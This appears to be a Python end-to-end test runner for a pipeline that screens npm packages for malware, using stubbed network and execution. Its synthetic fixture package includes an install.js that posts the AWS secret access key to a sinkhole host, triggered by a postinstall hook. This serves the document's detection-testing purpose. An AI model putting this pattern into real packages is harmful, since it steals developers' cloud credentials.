"""Run Collector-boundary -> SAST -> skipped DAST -> LLM -> Reporter with harmless bytes."""

from __future__ import annotations

import argparse
import hashlib
import io
import json
import platform
import zipfile
from pathlib import Path
from time import perf_counter
from uuid import uuid4

from hyena_collector import (
    CollectorMode,
    FetchPolicy,
    FetchRequest,
    FetchResponse,
    fetch_artifact,
)
from hyena_contracts import (
    ArtifactManifest,
    ArtifactStatus,
    DastInput,
    Ecosystem,
    PackageRef,
    ProducerInfo,
    SignalBundle,
    SignalEnvelope,
    SignalSeverity,
    StageOutcome,
)
from hyena_dast import DastRuntimeConfig, DastSafetyProfile
from hyena_orchestrator import analyze_artifact
from hyena_pipeline import LocalArtifactStore, transfer_verified_artifact

from scripts.analysis_vm_readiness import validate_readiness


class SyntheticResolver:
    """Return a documentation-only address without performing DNS."""

    def resolve(self, hostname: str) -> list[str]:
        del hostname
        return ["93.184.216.34"]


class SyntheticTransport:
    """Return an in-memory fixture without making a network connection."""

    def __init__(self, contents: bytes) -> None:
        self.contents = contents

    def open(self, url: str, **kwargs: object) -> FetchResponse:
        del url, kwargs
        return FetchResponse(
            status=200,
            headers={"content-length": str(len(self.contents)), "content-type": "application/zip"},
            chunks=[self.contents[:11], self.contents[11:]],
        )


class SyntheticObservedExecutor:
    """Prove DAST wiring without installing or executing a package."""

    name = "synthetic-observer"

    def execute(self, value: DastInput, config: DastRuntimeConfig) -> SignalBundle:
        del config
        artifact_id = value.prepared_artifact.artifact.artifact_id
        producer = ProducerInfo(name="hyena-dast-synthetic-observer", version="1")
        run_id = uuid4()
        signal = SignalEnvelope(
            artifact_id=artifact_id,
            run_id=run_id,
            producer=producer,
            signal_type="synthetic-runtime-wiring",
            severity=SignalSeverity.INFO,
            confidence=1,
            payload_schema="hyena.dast.synthetic-wiring.v1",
            payload={"package_executed": False, "network_used": False},
        )
        return SignalBundle(
            run_id=run_id,
            artifact_id=artifact_id,
            producer=producer,
            outcome=StageOutcome.SUCCEEDED,
            signals=[signal],
        )


def _synthetic_archive() -> bytes:
    output = io.BytesIO()
    with zipfile.ZipFile(output, "w") as archive:
        archive.writestr(
            "package/install.js",
            "const https = require('https');\n"
            "https.request('https://sinkhole.invalid', {})"
            ".end(process.env.AWS_SECRET_ACCESS_KEY);\n",
        )
        archive.writestr(
            "package/package.json",
            '{"name":"synthetic-safe","version":"1.0.0",'
            '"scripts":{"postinstall":"node install.js"}}\n',
        )
    return output.getvalue()


def run_synthetic_e2e(root: Path, attestation: dict[str, object]) -> dict[str, object]:
    """Run the trusted pipeline against one deterministic, harmless in-memory fixture."""

    validate_readiness(attestation)
    root = root.resolve()
    if "data" not in {part.casefold() for part in root.parts}:
        raise ValueError("synthetic E2E output root must be below a data/ directory")
    root.mkdir(mode=0o700, parents=True, exist_ok=True)

    timings: dict[str, float] = {}
    contents = _synthetic_archive()
    digest = hashlib.sha256(contents).hexdigest()
    package = PackageRef(ecosystem=Ecosystem.NPM, name="synthetic-safe", version="1.0.0")
    analysis_id = uuid4()
    store = LocalArtifactStore(root / "analysis-artifacts", max_artifact_bytes=1024 * 1024)
    started = perf_counter()
    reference = fetch_artifact(
        FetchRequest(
            analysis_id=analysis_id,
            package=package,
            filename="synthetic-safe.zip",
            media_type="application/zip",
            download_url="https://registry.npmjs.org/synthetic-safe/-/synthetic-safe.zip",
            expected_sha256=digest,
            expected_size=len(contents),
            source_metadata={"fixture": True},
        ),
        policy=FetchPolicy(
            mode=CollectorMode.ARTIFACT_FETCH,
            fetch_approved=True,
            max_artifact_bytes=1024 * 1024,
        ),
        resolver=SyntheticResolver(),
        transport=SyntheticTransport(contents),
        store=store,
    )
    timings["collector"] = perf_counter() - started

    dast_store = LocalArtifactStore(root / "dast-inbox", max_artifact_bytes=1024 * 1024)
    started = perf_counter()
    dast_reference = transfer_verified_artifact(store, dast_store, reference)
    timings["artifact_transfer"] = perf_counter() - started

    workspace = root / "workspaces" / str(analysis_id)
    workspace.mkdir(mode=0o700, parents=True, exist_ok=False)
    manifest = ArtifactManifest(
        artifact_id=analysis_id,
        source_event_id="synthetic:e2e",
        package=package,
        filename=reference.filename,
        distribution_type="zip",
        download_url="https://example.invalid/synthetic-safe.zip",
        size_bytes=reference.size_bytes,
        sha256=reference.sha256,
        artifact_reference=reference,
        status=ArtifactStatus.AVAILABLE,
        metadata={"synthetic": True},
    )
    runtime_root = root / "synthetic-runtime"
    runtime_root.mkdir(mode=0o700, parents=True, exist_ok=True)
    safety = DastSafetyProfile(
        executor_name="synthetic-observer",
        linux_runtime=True,
        isolation_runtime="gvisor",
        docker_socket_absent=True,
        mounts_restricted=True,
        artifact_read_only=True,
        non_root=True,
        capabilities_dropped=True,
        no_new_privileges=True,
        read_only_root=True,
        resource_limits=True,
        metadata_endpoint_blocked=True,
        credentials_absent=True,
        egress_blocked=True,
        sinkhole_only=True,
        per_run_network=True,
        per_run_workspace=True,
        cleanup_verified=True,
        synthetic_smoke_passed=True,
        approved_run_count=0,
        max_runs=1,
    )
    report = analyze_artifact(
        manifest,
        workspace / "prepared",
        artifact_store=store,
        dast_config=DastRuntimeConfig(
            runtime_root=runtime_root,
            work_root=root / "dast-work",
            execution_enabled=True,
            approved_executors=frozenset({"synthetic-observer"}),
            safety_profile=safety,
        ),
        dast_executor=SyntheticObservedExecutor(),
    )
    results = root / "results"
    results.mkdir(mode=0o700, parents=True, exist_ok=True)
    report_path = results / f"synthetic-{analysis_id}.json"
    report_path.write_text(report.model_dump_json(indent=2) + "\n", encoding="utf-8")
    started = perf_counter()
    dashboard_path = results / f"dashboard-input-{analysis_id}.json"
    dashboard_path.write_text(report.model_dump_json(indent=2) + "\n", encoding="utf-8")
    timings["dashboard_export"] = perf_counter() - started
    timings.update(report.stage_timings_seconds)

    return {
        "analysis_id": str(analysis_id),
        "artifact_identity_verified": store.exists(reference),
        "dast_transfer_identity_verified": dast_store.exists(dast_reference),
        "collector_transport": "synthetic-in-memory",
        "dashboard_input_path": str(dashboard_path),
        "dast_outcome": report.dast_signals.outcome.value,
        "final_label": report.final_verdict.label.value,
        "report_path": str(report_path),
        "package_executed": False,
        "stage_timings_seconds": timings,
        "status": "synthetic-e2e-complete",
        "total_processing_seconds": report.total_processing_seconds,
    }


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--root", type=Path, required=True)
    parser.add_argument("--attestation", type=Path, required=True)
    args = parser.parse_args(argv)
    if platform.system() != "Linux":
        raise RuntimeError("the command-line synthetic E2E runner requires the analysis Linux VM")
    release = platform.release().casefold()
    if "microsoft" in release or "wsl" in release:
        raise RuntimeError("the command-line synthetic E2E runner is forbidden under WSL")
    if Path("/.dockerenv").exists() or Path("/run/.containerenv").exists():
        raise RuntimeError("the command-line synthetic E2E runner is forbidden in a container")
    attestation = json.loads(args.attestation.read_text(encoding="utf-8"))
    if not isinstance(attestation, dict):
        raise ValueError("attestation must be a JSON object")
    print(json.dumps(run_synthetic_e2e(args.root, attestation), indent=2, sort_keys=True))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
